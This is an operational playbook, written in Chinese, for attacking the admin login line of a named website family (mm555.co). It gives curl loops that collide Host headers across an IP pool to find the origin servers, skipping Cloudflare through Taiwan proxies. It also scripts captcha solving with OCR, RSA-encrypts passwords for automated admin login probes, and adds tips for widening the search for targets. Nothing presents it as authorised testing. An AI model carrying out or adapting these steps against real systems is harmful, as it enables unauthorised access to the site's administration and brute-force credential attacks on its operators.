# 背景
mm555.co 族某管理线（vhost 形如 <线路号>-wuh5.mm555.co）是同族中唯一 admin 不过 IP 白名单、只卡口令层的线路。其历史 4 台落地源站可能随时退化为空体（vhost 被撤或迁移），此时不要放弃——管理线并未消失，用 IP 池做 Host 碰撞可重定位到新源站，且「admin 无 IP 白名单」结论在换源站后仍成立。

# 前置条件
1. 已知该线路的 vhost 名（Host 头用），历史落地源站 IP 列表，以及一个候选源站 IP 池（本例 52 个同族节点 IP）。
2. 出口需过源站 geo：用 region-TW 类代理出口（本例 CliProxy，每发新 sid），或先小样本试直连。
3. 工具：curl -k（固定 Host 直连源站）、python3 + ddddocr（四码验证码 OCR）、pycryptodome（RSA PKCS1_v1_5 加密口令）。
4. CF 正门对照（可选）：主域带旧 cf_clearance + region-JP/TW 才 200，无 cookie 均为 403 Just a moment——说明必须走源站直连而非 CF 正门。

# 步骤 A：确认历史源站是否退化（空体判定）
for ip in <历史源站1> <历史源站2> <历史源站3> <历史源站4>; do
  for path in / /Member/Login; do
    curl -k -s -o /dev/null -w "%{http_code} %{size_download}\n" \
      -x $TW_PROXY -H "Host: <线路号>-wuh5.<主域>" "https://$ip$path"
  done
done
判据：8/8 全 `200 0`（Content-Type: text/plain + Content-Length: 0，nginx/1.18.0 Ubuntu）= vhost 已撤/迁移，进入重定位。

# 步骤 B：IP 池 Host 碰撞重定位
对池内每个 IP 发：
  curl -k -s -o w_<ip>.out -w "HIT/MISS %{remote_ip} %{http_code} %{size_download}\n" \
    -H "Host: <线路号>-wuh5.<主域>" "https://<IP>/"
判据：
- 200/8364（管理员登录页标题）= 真命中；
- 403/10993 = geo 拦截页（需换出口 region 再验）；
- 200/0 或 5xx = miss。
命中后验证两通道：
  GET https://<新源站>/Member/Login（Host 同上）→ 200/7747 且 grep -c 'BEGIN PUBLIC KEY' = 1（textarea#pubkey 内 RSA 公钥可取）
  GET https://<新源站>/Free/VCode?_=0.1 → 200/1623 / image/Jpeg（验证码通道可用）

# 步骤 C：admin 无 IP 白名单二次坐实（错口令探针）
按标准登录协议连发 8 发（每发：新 region-TW sid + ddddocr 识别四码 + 从登录页取 RSA 公钥 PKCS1_v1_5 加密口令后 base64）：
  POST https://<新源站>/Member/AjaxLogin?_=0.3
  Host: <线路号>-wuh5.<主域>
  X-Requested-With: XMLHttpRequest
  Content-Type: application/x-www-form-urlencoded

  account=admin&password=<RSA_base64>&code=<四位码>&mfacode=
判据：
- 200 / 49B {"State":-1,"Msg":"用户名或密码不正确!"} = 已越过 IP 白名单、只卡口令层（白名单不存在于该账号）；
- 39B {"State":-1,"Msg":"登入的IP无效!"} = 有白名单，结论被推翻。
本例 8 发（8 个不同验证码、跨 3 个 TOTP 窗口，totp 值如 897607/807878，口令故意用错值 wrongpass123）全部 200/49B 同文，grep -c 'IP无效' = 0 → 二次坐实。

# 失败常见原因
1. 碰撞全 miss：IP 池太小或只覆盖旧网段；扩池（crt.sh 反查、同族证书/ASN 邻段）再撞。
2. 命中 IP 但 / 200/0：该 IP 上 vhost 也被撤，继续撞下一个 200/8364 的。
3. 403/10993 geo 页：出口 region 不对，换 TW/JP 节点重验，别当成 miss 丢弃。
4. 探针发数太少：TOTP/验证码窗口偶发失败可能单发 49B 之外的形态，至少 5 发以上看是否稳定 49B，零 39B 才算坐实。
5. CF 正门 403 Just a moment：走正门必须带有效 cf_clearance，本打法全程绕开 CF 用源站直连。